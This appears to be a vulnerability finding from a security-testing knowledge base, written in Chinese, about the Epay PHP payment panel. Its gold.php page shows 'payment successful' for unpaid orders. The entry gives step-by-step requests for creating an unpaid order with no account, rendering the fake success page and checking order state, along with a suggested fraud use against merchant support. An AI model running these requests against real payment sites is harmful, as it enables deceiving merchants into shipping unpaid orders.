# 易支付 gold.php 命中分支不校验订单状态 → 未付款单渲染为「支付成功」页

## 一句话
`/gold.php?out_trade_no=<任意存在单号>` 命中后**只取 trade_no 与 money**，不判断 `$order['status']`，
直接把「¥金额 + 支付成功！请点击按钮返回商家页面 + pay/return/<trade_no>/」渲染给任何匿名访问者。
一张 status=0 的待支付单也能生成"付款成功"页；而同一数据库的 `getshop.php` 对同一单返回「未付款」，
同代码库的 `user/test.php` 也有 `if($row['status']!=1)sysmsg('订单未完成支付')`——两处都校验、唯独 gold.php 不校验，
是「遗漏」而非「设计」的决定性对照。

## 前置条件
1. 彩虹易支付 / maajiko-Epay 系 PHP 面板，根目录 `gold.php` 可访问。
2. 零账号 / 零 Cookie / 零签名（`gold.php` 里 `$nosession=true`，`includes/common.php` 连 `session_start()` 都不执行）。
3. `curl -sk --noproxy '*'` 直连 + 桌面 Chrome UA + 串行 ≥3s（走代理会改写响应体 → 假阴性）。
4. 需一个**存在**的单号；可零账号自建（`/user/test.php` 取 csrf → `POST /user/ajax.php?act=testpay money=1&typeid=1`，落库 status=0）。

## 三档响应（ai-airdrop 实例实测）
| 请求 | 结果 |
|---|---|
| `/gold.php`（空参） | 200，「订单号不能为空」 |
| `?out_trade_no=2099123123595999999` | 200 / 2974B / md5 dd1512c1fc1c42a2ed81da731fe8c1ce，「订单号不存在<br/>out_trade_no=…」 |
| `?out_trade_no=<status=0 自建单>` | 200 / 3065B / md5 3a6bffe1ada97e122e3a9de02ed08451，`<div class="text">¥1.00</div>` + `<p>支付成功！请点击按钮返回商家页面</p>` + `jumpOutUrl:'…/pay/return/<TRADE_NO>/'`（出现两次） |
| 同上 + `sub_mch_id=999999&check_code=deadbeefdeadbeef` | 200 / 3065B / **md5 相同，cmp IDENTICAL** |

## 建单步骤（零账号，供无单号时自给）
```
GET  /user/test.php                      → 200，页面含 csrf_token=… 且 captcha_open = 0（无图形验证码）
POST /user/ajax.php?act=testpay
     X-Requested-With: XMLHttpRequest
     Referer: https://<pay-host>/user/test.php
     Origin:  https://<pay-host>
     money=1&typeid=1&csrf_token=<取自上一发>
→ 200 / 85B {"code":0,"msg":"succ","url":"../submit2.php?typeid=1&trade_no=<TRADE_NO>"}
```
源码 `user/ajax.php` L42 的 INSERT 显式写死 `status=0`，所以这张单一定处于待支付态——
这正是本缺陷的输入前提：**缺陷页宣称的"支付成功"与服务端记录的 0 状态直接对立。**

## 决定性反证（缺这一步就会把"该单其实付过款"当成前提）
```
GET /getshop.php?trade_no=<同一单号>   Referer: https://<pay-host>/
→ 200 / 38B  {"code":-1,"msg":"未付款"}
```
⇒ 服务端自己判定未付款，gold.php 却已宣称支付成功。

## 源码判据（maajiko/Epay gold.php L10-28 + 模板 L72/L74）
```php
$sub_mch_id = $_GET['sub_mch_id'];   // L10 读出后全文件无引用
$check_code = $_GET['check_code'];   // L12 读出后全文件无引用
$order = $DB->getRow("SELECT * FROM pre_order WHERE trade_no=:trade_no limit 1", ...);
if(!$order) $order = ... api_trade_no ...;
if(!$order) $order = ... bill_mch_trade_no ...;
if($order){ $trade_no=$order['trade_no']; $jump_url=$siteurl.'pay/return/'.$trade_no.'/'; }
else { $errmsg = '订单号不存在<br/>out_trade_no='.$out_trade_no; }
// 全程没有 $order['status'] 判断
```
模板：`¥<?php echo $order['money']?>`、写死「支付成功！请点击按钮返回商家页面」。
对照：`user/test.php` L6 `if($row['status']!=1)sysmsg('订单未完成支付');`。

## 危害边界（不夸大）
- **只读**：不写订单状态、不改金额、不触发退款或回调、不影响真实支付链路。
- 实际能力：零凭据为任意**已存在**的单号生成带真实金额与真实 trade_no 的「付款成功」页 + 读取该单应付金额 + 确认单号存在。
- 单号可枚举性：`trade_no = date('YmdHis')+rand(11111,99999)`（19 位、末 5 位随机），无批量遍历能力；但可借 `getshop.php` 的两态支付判定按时间窗筛选有效单号。
- 典型利用：对客服/发货方出示"已付款"截图与 gold.php 真实域名页面；不能替代支付回调，不产生发货。

## 常见失败/误判原因
1. 只打命中档、不做 `getshop.php` 对照 → 会把「该单确实已支付」当成缺陷，或反之把缺陷漏掉。**必须一发对照。**
2. 用不存在单号 → 只落在「订单号不存在」档，看不到 status 盲渲染。
3. 走代理 → 响应被改写/截断，三档全同。
4. 该实例模板差异：kb#28127 的注意项称「ai-airdrop 系实例命中档只有支付成功没有金额」——**本次实测该实例确实回显 ¥金额**，请以实际响应为准，勿照抄旧结论。
5. 别把 `sub_mch_id`/`check_code` 当鉴权参数去试——源码里它们根本不被使用（cmp IDENTICAL 已证）。

## 与既有条目的关系
- **kb#28127**（gold.php?out_trade_no= 零鉴权三档订单存在性 + 金额读取 oracle）：讲「能不能读到别人的单」，本条讲「读到了以后被宣称为已付款」——同文件、不同缺陷面，可并列复用。
- **kb#27758**（gold.php/cashier.php 输出编码缺口）：同一入口的 output encoding validation 面，与本条互不替代。
- 本条 = task#203 finding 2973（business-logic / medium），执行意图 #109876；归档 polarity=positive（可复用的已验证缺陷，非背景资料）。